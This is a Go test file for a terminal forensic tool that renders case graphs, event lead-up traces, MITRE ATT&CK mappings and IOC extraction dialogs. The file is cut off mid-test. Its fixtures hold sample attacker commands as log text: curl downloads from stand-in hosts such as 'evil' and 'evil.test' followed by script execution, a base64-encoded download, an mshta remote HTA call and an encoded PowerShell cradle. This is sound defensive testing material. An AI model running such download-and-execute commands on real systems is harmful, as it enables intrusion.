package main

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
)

func TestClipAndPadRunes(t *testing.T) {
	if got := clipRunes("hello\nworld", 20); got != "hello world" {
		t.Fatalf("unexpected clip: %q", got)
	}
	if got := clipRunes("abcdefghijklmno", 8); got != "abcde..." {
		t.Fatalf("unexpected ellipsis clip: %q", got)
	}
	if got := padRunes("hi", 5); len([]rune(got)) != 5 {
		t.Fatalf("expected padded width 5, got %d (%q)", len([]rune(got)), got)
	}
}

func TestVisibleRuneLenAndRenderBoxAlignment(t *testing.T) {
	styled := ansiAccent + "hello" + ansiReset + " " + ansiRed + "world" + ansiReset
	if got := visibleRuneLen(styled); got != 11 {
		t.Fatalf("expected visible length 11, got %d", got)
	}
	box := renderBox("Events (2)", "FINDINGS", []string{styled, "short"}, 40, 5, true, ansiAccent)
	if len(box) != 5 {
		t.Fatalf("expected box height 5, got %d", len(box))
	}
	for i, ln := range box {
		if got := visibleRuneLen(ln); got != 40 {
			t.Fatalf("line %d width mismatch: got %d, want 40 (%q)", i, got, ln)
		}
	}
	spark := renderSparkline([]int{0, 2, 5, 10, 3, 1}, 12)
	if got := visibleRuneLen(spark); got != 12 {
		t.Fatalf("expected sparkline width 12, got %d", got)
	}
}

func TestRenderEventsAndLeadupView(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary: GraphSummary{
			DBPath:     "case.db",
			Events:     12,
			Findings:   3,
			Nodes:      4,
			Edges:      5,
			Traces:     1,
			HostsCount: 2,
			SevCounts:  map[string]int{"critical": 1, "high": 1, "medium": 1},
			Sparkline:  []int{1, 2, 5, 3, 8, 2},
			TimeStart:  "2026-12-01 10:00:00",
			TimeEnd:    "2026-12-01 10:15:00",
		},
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", Text: "curl http://evil/ldap.py -o ldap.py", Severity: "high", RuleName: "curl"},
			{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Source: "auth.log", Text: "python3 ldap.py", Severity: "critical", RuleName: "exec"},
		},
		SelectedEventIdx: 1,
		PinnedEvents:     map[int]bool{2: true},
		Leadup: &EventLeadup{
			Target:      EventListItem{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			LinkedNodes: []Node{{ID: 1, NodeType: "artifact", Label: "ldap.py"}},
			Steps: []LeadupStep{
				{StepIndex: 1, EventID: 1, Stage: "trace", Reason: "TRACE:ORIGIN-001", TS: "2026-12-01 10:00:00", Host: "web01", Text: "curl http://evil/ldap.py -o ldap.py"},
				{StepIndex: 2, EventID: 2, Stage: "target", Reason: "TARGET EVENT", IsTarget: true, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			},
		},
		LeadupSelIdx: 1,
	}

	out := RenderScreen(app, 110, 32)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "[1] Events & Trace", "Activity Timeline", "PIN:1", "TRACE:ORIGIN-001", "TARGET", "python3 ldap.py", "↓"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected events view to contain %q", needle)
		}
	}

	app.openExtractModal()
	outExt := RenderScreen(app, 110, 32)
	if !strings.Contains(outExt, "Extract Findings & Report") || !strings.Contains(outExt, "Pinned") || !strings.Contains(outExt, "motlhala_pinned.pdf") {
		t.Fatalf("expected smart extract modal pre-filled for pinned events, got: %s", outExt)
	}
}

func TestRenderThreePaneLayoutAndModal(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Summary: GraphSummary{
			DBPath: "case.db",
			Nodes:  2,
			Edges:  1,
			Events: 1,
			Traces: 1,
		},
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high", InDegree: 0, OutDegree: 1, EventCount: 1, TraceCount: 1},
			{ID: 2, NodeKey: "ip:10.10.10.50", NodeType: "ip", Label: "10.10.10.50", Severity: "high", InDegree: 1, OutDegree: 0, EventCount: 1, TraceCount: 1},
		},
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			OutboundEdges: []Edge{
				{ID: 10, SrcNodeID: 1, DstNodeID: 2, RelType: "SSH_TO", SrcType: "host", SrcLabel: "web01", DstType: "ip", DstLabel: "10.10.10.50", TS: "2026-12-01 10:00:00", TraceCode: "SEQ-001"},
			},
			Events: []EventItem{
				{ID: 5, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", LineNo: 12, Text: "ssh svc@10.10.10.50", Role: "command_exec"},
			},
			Traces: []TraceItem{
				{ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Cred -> SSH", Severity: "critical", Steps: []TraceStep{{StepIndex: 1, Stage: "pivot", Summary: "SSH pivot"}}},
			},
		},
		FocusPane:    PaneGraph,
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	out := RenderScreen(app, 100, 30)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "web01", "SSH_TO", "10.10.10.50", "SEQ-001", "ssh svc@10.10.10.50"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected rendered frame to contain %q", needle)
		}
	}

	app.InspectorTab = TabTraces
	outTr := RenderScreen(app, 100, 30)
	if !strings.Contains(outTr, "Cred -> SSH") {
		t.Fatalf("expected Traces tab to contain trace title")
	}

	app.Modal = &ModalState{Kind: ModalHelp, Title: "Keybindings Help"}
	outHelp := RenderScreen(app, 100, 30)
	if !strings.Contains(outHelp, "Keybindings Help") {
		t.Fatalf("expected Help modal overlay")
	}
}

func TestRPCResponseDecode(t *testing.T) {
	raw := `{"id":1,"ok":true,"result":{"nodes":[{"id":1,"node_key":"host:web01","node_type":"host","label":"web01","severity":"high"}]}}`
	var resp rpcResponse
	if err := json.Unmarshal([]byte(raw), &resp); err != nil {
		t.Fatalf("unmarshal failed: %v", err)
	}
	if !resp.OK {
		t.Fatalf("expected ok=true")
	}
	var payload struct {
		Nodes []Node `json:"nodes"`
	}
	if err := json.Unmarshal(resp.Result, &payload); err != nil {
		t.Fatalf("result unmarshal failed: %v", err)
	}
	if len(payload.Nodes) != 1 || payload.Nodes[0].Label != "web01" {
		t.Fatalf("unexpected decoded nodes: %+v", payload.Nodes)
	}
}

func TestParseKeysMultiAndSS3(t *testing.T) {
	burst := []byte("\x1b[B\x1b[Bjj\x1bOA\x1b[1;5D\x1b[5~\x1b[Z\x1b[200~")
	evs, consumed := parseKeys(burst)
	if consumed != len(burst) {
		t.Fatalf("expected all %d bytes consumed, got %d", len(burst), consumed)
	}
	want := []KeyEvent{
		{Kind: KeyDown},
		{Kind: KeyDown},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyUp},
		{Kind: KeyLeft},
		{Kind: KeyPgUp},
		{Kind: KeyShiftTab},
	}
	if len(evs) != len(want) {
		t.Fatalf("expected %d events, got %d: %+v", len(want), len(evs), evs)
	}
	for i := range want {
		if evs[i] != want[i] {
			t.Fatalf("event %d mismatch: got %+v, want %+v", i, evs[i], want[i])
		}
	}

	partial := []byte{'a', 0xc3}
	evs2, c2 := parseKeys(partial)
	if c2 != 1 || len(evs2) != 1 || evs2[0].Rune != 'a' {
		t.Fatalf("unexpected partial UTF-8 parse: consumed=%d evs=%+v", c2, evs2)
	}
}

func TestInspectorCacheAndCappedHeader(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
		},
		Detail: &NodeDetail{
			Node:          Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			InboundEdges:  []Edge{{ID: 1, SrcType: "ip", SrcLabel: "10.0.0.1", RelType: "SSH_TO", DstType: "host", DstLabel: "web01"}},
			OutboundEdges: []Edge{{ID: 2, SrcType: "host", SrcLabel: "web01", RelType: "SSH_TO", DstType: "ip", DstLabel: "10.0.0.2"}},
			TotalInbound:  12,
			TotalOutbound: 45,
			Events:        []EventItem{{ID: 1, TS: "2026-12-01 10:00:00", Role: "cmd", Source: "auth", LineNo: 1, Text: "ssh 10.0.0.2"}},
		},
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	lines1 := app.buildInspectorLines(80)
	lines2 := app.buildInspectorLines(80)
	if len(lines1) == 0 || &lines1[0] != &lines2[0] {
		t.Fatalf("expected cached inspector lines slice to be reused")
	}

	out := RenderScreen(app, 100, 24)
	if !strings.Contains(out, "in:1/12") || !strings.Contains(out, "out:1/45") {
		t.Fatalf("expected capped edge counts in header, got: %s", out)
	}

	app.Nodes = append(app.Nodes, Node{ID: 2, NodeKey: "host:db01", NodeType: "host", Label: "db01"})
	app.SelectedNodeIdx = 1
	app.LoadingNodeID = 2
	outLoad := RenderScreen(app, 100, 24)
	if !strings.Contains(outLoad, "loading...") || !strings.Contains(outLoad, "Focus: [HOST] web01") {
		t.Fatalf("expected stable focus header with loading indicator on right")
	}
}

func TestTracesDecodedBase64ToggleAndExtractDefault(t *testing.T) {
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewGraph,
		FocusPane:    PaneInspector,
		InspectorTab: TabTraces,
		ShowDecoded:  true,
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "critical"},
			Traces: []TraceItem{
				{
					ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Encoded Exec", Severity: "critical",
					Steps: []TraceStep{
						{
							StepIndex: 1, Stage: "exec", Summary: "Base64 command",
							EventTS:      "2026-12-01 10:00:00",
							EventText:    "echo Y3VybCBodHRwOi8vZXZpbC50ZXN0 | base64 -d",
							EventDecoded: "curl http://evil.test",
						},
					},
				},
			},
		},
	}
	onOut := RenderScreen(app, 110, 30)
	if !strings.Contains(onOut, "[B64]") || !strings.Contains(onOut, "curl http://evil.test") || !strings.Contains(onOut, "B:b64 ON") {
		t.Fatalf("expected decoded base64 text in Traces tab when ShowDecoded=true, got: %s", onOut)
	}

	app.ShowDecoded = false
	offOut := RenderScreen(app, 110, 30)
	if strings.Contains(offOut, "curl http://evil.test") || !strings.Contains(offOut, "press B to show") || !strings.Contains(offOut, "B:b64 OFF") {
		t.Fatalf("expected hidden base64 prompt in Traces tab when ShowDecoded=false, got: %s", offOut)
	}

	app.ShowDecoded = true
	app.openExtractModal()
	if app.Modal == nil || app.Modal.Kind != ModalExtract || extractScopeOptions[app.ExtractScopeIdx].key != "node_traces" || !app.ExtractIncludeDecoded || extractFormatOptions[app.ExtractFormatIdx].key != "pdf" {
		t.Fatalf("expected extract modal to default to node_traces + pdf + IncludeDecoded=true, got: scopeIdx=%d fmtIdx=%d dec=%v", app.ExtractScopeIdx, app.ExtractFormatIdx, app.ExtractIncludeDecoded)
	}

	// Verify Lead-Up Trace also displays decoded Base64 sub-line
	app.Modal = nil
	app.ActiveView = ViewEvents
	app.Leadup = &EventLeadup{
		Target: EventListItem{ID: 7, TS: "2026-12-01 10:00:00", Host: "web01"},
		Steps: []LeadupStep{
			{StepIndex: 1, EventID: 7, Stage: "target", IsTarget: true, TS: "2026-12-01 10:00:00", Host: "web01", Text: "echo ...", DecodedText: "curl http://evil.test/ldap.py"},
		},
	}
	luOut := RenderScreen(app, 110, 28)
	if !strings.Contains(luOut, "curl http://evil.test/ldap.py") || !strings.Contains(luOut, "[B64]") {
		t.Fatalf("expected Lead-Up Trace to render decoded Base64 line")
	}
}

func TestSanitizeControlAndEmbeddedANSI(t *testing.T) {
	dirty := "bad\x1b[31mred\x1b[0m\x08\x00\x1b]0;title\x07ok"
	clean := sanitizeOneLine(dirty)
	if strings.ContainsRune(clean, '\x1b') || strings.ContainsRune(clean, '\x08') || strings.ContainsRune(clean, '\x00') {
		t.Fatalf("sanitizeOneLine leaked control/escape chars: %q", clean)
	}
	if !strings.Contains(clean, "badred") || !strings.Contains(clean, "ok") {
		t.Fatalf("sanitizeOneLine mangled text: %q", clean)
	}
	box := renderBox("Test", "", []string{clean}, 32, 3, true, ansiAccent)
	for i, ln := range box {
		if got := visibleRuneLen(ln); got != 32 {
			t.Fatalf("row %d width mismatch: got %d, want 32", i, got)
		}
	}
}

func TestNodesPaneTableAndExplicitRowAddressing(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		FocusPane:  PaneNodes,
		TypeFilter: "host",
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high", InDegree: 1, OutDegree: 3, EventCount: 12},
			{ID: 2, NodeKey: "host:db01", NodeType: "host", Label: "db01", Severity: "medium", InDegree: 2, OutDegree: 0, EventCount: 4},
		},
	}
	out := RenderScreen(app, 110, 26)
	for _, needle := range []string{"\x1b[?2026h", "\x1b[?2026l", "\x1b[1;1H", "\x1b[2;1H", "TYPE", "NODE", "DEG", "EV", "ALL", "HOST", "CRED", "ARTF", "1/2 · HOST"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected rendered Nodes view to contain %q", needle)
		}
	}
}

func TestMitreAttackLinksRenderedInTUI(t *testing.T) {
	ref := MitreRef{
		ID:     "T1218.005",
		Name:   "Mshta",
		Tactic: "Defense Evasion",
		URL:    "https://attack.mitre.org/techniques/T1218/005/",
	}
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneLeadup,
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-10 10:00:00", Host: "wkst01", Severity: "high", RuleName: "MSHTA", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}, Text: "mshta.exe https://x/a.hta"},
		},
		Leadup: &EventLeadup{
			Target: EventListItem{ID: 1, TS: "2026-12-10 10:00:00", Host: "wkst01"},
			Steps: []LeadupStep{
				{StepIndex: 1, EventID: 1, Stage: "target", IsTarget: true, TS: "2026-12-10 10:00:00", Host: "wkst01", Text: "mshta.exe https://x/a.hta", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}},
			},
		},
	}
	evOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"[T1218.005]", "[ATT&CK]", "Mshta", "https://attack.mitre.org/techniques/T1218/005/"} {
		if !strings.Contains(evOut, needle) {
			t.Fatalf("expected Events/Lead-Up view to contain %q", needle)
		}
	}

	app.ActiveView = ViewGraph
	app.FocusPane = PaneInspector
	app.InspectorTab = TabTraces
	app.Detail = &NodeDetail{
		Node: Node{ID: 1, NodeKey: "host:wkst01", NodeType: "host", Label: "wkst01", Severity: "high"},
		Traces: []TraceItem{
			{
				ID: 1, TraceID: "SEQ-001", Title: "LOLBin Chain", Kind: "sequence", Severity: "high",
				Steps: []TraceStep{
					{StepIndex: 1, Stage: "exec", RuleID: "art_t1218_005_mshta", Severity: "high", Summary: "MSHTA", EventTS: "2026-12-10 10:00:00", EventText: "mshta.exe https://x/a.hta", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}},
				},
			},
		},
	}
	grOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"[T1218.005]", "[ATT&CK]", "Defense Evasion", "https://attack.mitre.org/techniques/T1218/005/"} {
		if !strings.Contains(grOut, needle) {
			t.Fatalf("expected Graph Traces view to contain %q", needle)
		}
	}
}

func TestMitreBreakdownViewAndFilterNavigation(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewMitre,
		FocusPane:  PaneMitreTactics,
		Mitre: MitreBreakdown{
			TotalFindings:   3,
			TotalTechniques: 2,
			TotalTactics:    2,
			Tactics: []MitreTacticStat{
				{Tactic: "Defense Evasion", Findings: 2, Events: 2, Techniques: 1, Hosts: 1, MaxSeverity: "high"},
				{Tactic: "Credential Access", Findings: 1, Events: 1, Techniques: 1, Hosts: 1, MaxSeverity: "critical"},
			},
			Techniques: []MitreTechStat{
				{ID: "T1218.005", Name: "Mshta", Tactic: "Defense Evasion", URL: "https://attack.mitre.org/techniques/T1218/005/", Findings: 2, Events: 2, Hosts: []string{"wkst01"}, MaxSeverity: "high"},
				{ID: "T1003.001", Name: "LSASS Memory", Tactic: "Credential Access", URL: "https://attack.mitre.org/techniques/T1003/001/", Findings: 1, Events: 1, Hosts: []string{"wkst01"}, MaxSeverity: "critical"},
			},
		},
	}

	out := RenderScreen(app, 120, 28)
	for _, needle := range []string{
		"[3] MITRE ATT&CK",
		"ALL TACTICS",
		"Defense Evasion",
		"Credential Access",
		"T1218.005",
		"Mshta",
		"https://attack.mitre.org/techniques/T1218/005/",
		"wkst01",
	} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected MITRE view to contain %q", needle)
		}
	}

	// Select Defense Evasion tactic, switch to Techniques pane, press Enter -> filters Events by T1218.005
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	if app.SelectedTacticIdx != 1 {
		t.Fatalf("expected SelectedTacticIdx=1, got %d", app.SelectedTacticIdx)
	}
	if len(app.filteredMitreTechs()) != 1 || app.filteredMitreTechs()[0].ID != "T1218.005" {
		t.Fatalf("expected filtered techs to contain only T1218.005, got %+v", app.filteredMitreTechs())
	}
	handleKey(app, nil, KeyEvent{Kind: KeyTab}, nil)
	if app.FocusPane != PaneMitreTechs {
		t.Fatalf("expected PaneMitreTechs focus after Tab, got %v", app.FocusPane)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.ActiveView != ViewEvents || app.MitreFilter != "T1218.005" {
		t.Fatalf("expected ViewEvents with MitreFilter=T1218.005, got view=%v filter=%q", app.ActiveView, app.MitreFilter)
	}

	evFiltered := RenderScreen(app, 120, 28)
	if !strings.Contains(evFiltered, "ATT&CK:T1218.005") {
		t.Fatalf("expected active ATT&CK filter badge in Events header")
	}

	// Pressing 'M' while in Events with an active filter clears it
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'M'}, nil)
	if app.MitreFilter != "" {
		t.Fatalf("expected M to clear MitreFilter, got %q", app.MitreFilter)
	}
}

func TestIOCExtractModalShortcutAndPrefill(t *testing.T) {
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewEvents,
		FocusPane:    PaneEventList,
		MitreFilter:  "T1105",
		EventQuery:   "curl",
		FindingsOnly: true,
		ShowDecoded:  true,
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract {
		t.Fatalf("expected ModalIOCExtract on 'i', got %+v", app.Modal)
	}
	if !app.IOCPickerChecks["net_ip_fqdn"] || !app.IOCPickerFindingsOnly || !app.IOCPickerDecodeB64 {
		t.Fatalf("unexpected IOC picker defaults: checks=%+v findings=%v b64=%v", app.IOCPickerChecks, app.IOCPickerFindingsOnly, app.IOCPickerDecodeB64)
	}
	// Toggle Credential Access and File Artefacts checkboxes
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if !app.IOCPickerChecks["cred_access"] || !app.IOCPickerChecks["artifact"] {
		t.Fatalf("expected cred_access and artifact checked, got %+v", app.IOCPickerChecks)
	}
	out := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Extract Evidence / IOCs to CSV", "IPs & FQDNs", "Credential Access", "File Artefacts", "internet/internal IP scope", "T1105", "Query: curl", "i:IOCs"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected IOC picker render to contain %q", needle)
		}
	}
}

func TestHostPickerModalAndFilteredIOCPrefill(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary:    GraphSummary{Events: 30, HostsCount: 3, TotalHosts: 3},
		AvailableHosts: []HostStat{
			{Host: "web01", Events: 10, Findings: 5, Critical: 1, High: 2},
			{Host: "app02", Events: 12, Findings: 3, Critical: 0, High: 1},
			{Host: "db03", Events: 8, Findings: 2, Critical: 1, High: 0},
		},
	}

	// Open Host Picker with 'H', select web01 and db03, press Enter to apply
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'H'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalHostPicker {
		t.Fatalf("expected ModalHostPicker on 'H', got %+v", app.Modal)
	}
	pickerOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Focus Hosts", "web01", "app02", "db03"} {
		if !strings.Contains(pickerOut, needle) {
			t.Fatalf("expected Host Picker render to contain %q", needle)
		}
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil) // toggle web01
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)            // app02
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)            // db03
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil) // toggle db03
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)

	if len(app.FocusHosts) != 2 || app.FocusHosts[0] != "web01" || app.FocusHosts[1] != "db03" {
		t.Fatalf("expected FocusHosts=[web01 db03], got %v", app.FocusHosts)
	}

	evOut := RenderScreen(app, 120, 28)
	if !strings.Contains(evOut, "HOSTS:web01,db03") {
		t.Fatalf("expected HOSTS:web01,db03 badge in Events view")
	}

	// Press 'i' -> IOC checkbox picker displays active Hosts: web01, db03
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract {
		t.Fatalf("expected ModalIOCExtract on 'i'")
	}
	iocOut := RenderScreen(app, 120, 28)
	if !strings.Contains(iocOut, "web01, db03") {
		t.Fatalf("expected IOC picker banner to show focused hosts 'web01, db03'")
	}
}

func TestEventDetailModalOnTargetEnter(t *testing.T) {
	ref := MitreRef{ID: "T1059.001", Name: "PowerShell", Tactic: "Execution", URL: "https://attack.mitre.org/techniques/T1059/001/"}
	var decLines []string
	for i := 1; i <= 30; i++ {
		decLines = append(decLines, fmt.Sprintf("dec_line_%02d payload", i))
	}
	multiDecoded := strings.Join(decLines, "\n")
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneLeadup,
		Leadup: &EventLeadup{
			Target: EventListItem{ID: 42, TS: "2026-12-12 09:00:00", Host: "web01"},
			Steps: []LeadupStep{
				{
					StepIndex: 1, EventID: 42, Stage: "target", IsTarget: true,
					TS: "2026-12-12 09:00:00", Host: "web01", Source: "edr",
					File: "edr.log", LineNo: 7, Severity: "critical",
					RuleName: "PowerShell Download Cradle",
					Text:     "powershell -enc QUFBQQ==", DecodedText: multiDecoded,
					MitreAttack: []MitreRef{ref},
				},
			},
		},
		LeadupSelIdx: 0,
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEventDetail || app.EventDetail == nil {
		t.Fatalf("expected Enter on TARGET to open ModalEventDetail, got %+v", app.Modal)
	}
	out := RenderScreen(app, 120, 30)
	for _, needle := range []string{"Event #42 Detail", "PowerShell Download Cradle", "https://attack.mitre.org/techniques/T1059/001/", "Decoded Base64 Payload", "dec_line_01 payload", "y:copy", "x:extract"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected Event Detail modal to contain %q", needle)
		}
	}
	// Multi-line decoded content preserves newlines (line 1 and line 2 are separate) and scrolls to line 30
	if strings.Contains(out, "dec_line_01 payload dec_line_02 payload") {
		t.Fatalf("expected decoded Base64 newlines to be preserved, not flattened")
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnd}, nil)
	outEnd := RenderScreen(app, 120, 30)
	if !strings.Contains(outEnd, "dec_line_30 payload") {
		t.Fatalf("expected scrolled Event Detail modal to reach dec_line_30 payload")
	}
}

func TestRebuildFilesModalRenderAndToggle(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
	}
	app.openRebuildModal(nil)
	app.RebuiltFiles = []RebuiltFileItem{
		{
			Key: "web01:/tmp/drop.sh", Host: "web01", Path: "/tmp/drop.sh",
			SizeBytes: 22, SHA256: "abc123", WriteCount: 1,
			FirstSeen: "2026-12-12 09:00:00", LastSeen: "2026-12-12 09:00:00",
			Methods: []string{"base64_decode"}, MitreTechniques: "T1140 (Deobfuscate)",
			Preview: "#!/bin/sh\necho pwned\n",
		},
	}
	app.RebuildChecks = map[string]bool{"web01:/tmp/drop.sh": true}
	out := RenderScreen(app, 120, 30)
	for _, needle := range []string{"Rebuild & Export Files from Logs", "web01:/tmp/drop.sh", "base64_decode", "abc123", "echo pwned"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected Rebuild Files modal to contain %q", needle)
		}
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if app.RebuildChecks["web01:/tmp/drop.sh"] {
		t.Fatalf("expected Space to uncheck web01:/tmp/drop.sh")
	}
}

func TestEventNoiseAndEditAttributesModal(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary:    GraphSummary{Events: 1, NoiseCount: 1, HostsCount: 1, TotalHosts: 1},
		Events: []EventListItem{
			{
				ID: 7, TS: "2026-12-13 09:00:00", Host: "web01", Source: "edr",
				File: "edr.log", LineNo: 3, Text: "curl https://noisy.invalid/ping",
				TriageStatus: "noise", Severity: "low", Notes: "healthcheck",
			},
		},
		SelectedEventIdx: 0,
	}

	hiddenOut := RenderScreen(app, 120, 28)
	if !strings.Contains(hiddenOut, "NOISE:hidden(1)") {
		t.Fatalf("expected Events header to show NOISE:hidden(1)")
	}

	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'V'}, nil)
	if !app.ShowNoise {
		t.Fatalf("expected V to toggle ShowNoise on")
	}
	app.StatusMsg = ""
	shownOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"+NOISE(1)", "[NOISE]", "m:marker", "N:noise", "V:noise", "e:edit"} {
		if !strings.Contains(shownOut, needle) {
			t.Fatalf("expected Events view with noise visible to contain %q", needle)
		}
	}

	// Open toggle-based edit attributes modal directly from Events view with 'e'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'e'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEditEvent || app.EditEventID != 7 {
		t.Fatalf("expected ModalEditEvent for event #7 on 'e', got %+v", app.Modal)
	}
	editOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Edit Event #7 Attributes", "immutable", "Status", "Noise", "Severity", "Auto", "Verified", "Marker", "Host: web01", "Source: edr", "Notes", "healthcheck"} {
		if !strings.Contains(editOut, needle) {
			t.Fatalf("expected Edit Event modal to contain %q, got: %s", needle, editOut)
		}
	}
	// Cycle Status: Noise -> Active -> Suspicious -> Confirmed (auto-verifies)
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // Active
	if editStatusOptions[app.EditEventStatusIdx].key != "active" {
		t.Fatalf("expected active status, got %q", editStatusOptions[app.EditEventStatusIdx].key)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // Suspicious
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // Confirmed
	if editStatusOptions[app.EditEventStatusIdx].key != "confirmed" || !app.EditEventVerified {
		t.Fatalf("expected confirmed status + auto-verified, got status=%q ver=%v", editStatusOptions[app.EditEventStatusIdx].key, app.EditEventVerified)
	}
	// Cycle Severity: Auto -> Info -> Low
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil) // Info
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil)           // Low
	if editSeverityOptions[app.EditEventSevIdx].key != "low" {
		t.Fatalf("expected low severity override, got %q", editSeverityOptions[app.EditEventSevIdx].key)
	}
	// Toggle Verified off
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if app.EditEventVerified {
		t.Fatalf("expected Space on Verified row to toggle off")
	}
	// Open MITRE marker picker from Row 3 and return staged value to ModalEditEvent
	app.MitreCatalog = []MitreCatalogItem{
		{ID: "T1518.001", Name: "Security Software Discovery", Tactic: "Discovery", Category: "discovery", URL: "https://attack.mitre.org/techniques/T1518/001/"},
	}
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil) // Row 3 (Marker)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'm'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalMitrePicker || !app.MitrePickerReturnEdit {
		t.Fatalf("expected ModalMitrePicker returning to EditEvent, got %+v", app.Modal)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEditEvent || app.EditEventMitre != "T1518.001" || !app.EditEventVerified {
		t.Fatalf("expected staged marker T1518.001 returned to ModalEditEvent, got modal=%+v mitre=%q ver=%v", app.Modal, app.EditEventMitre, app.EditEventVerified)
	}
	// Reset Marker to auto with Ctrl+X
	handleKey(app, nil, KeyEvent{Kind: KeyCtrlX}, nil)
	if app.EditEventMitre != "" {
		t.Fatalf("expected Ctrl+X on Marker row to reset to auto, got %q", app.EditEventMitre)
	}
	// Move to Notes (Row 4) and test mid-string cursor edit
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
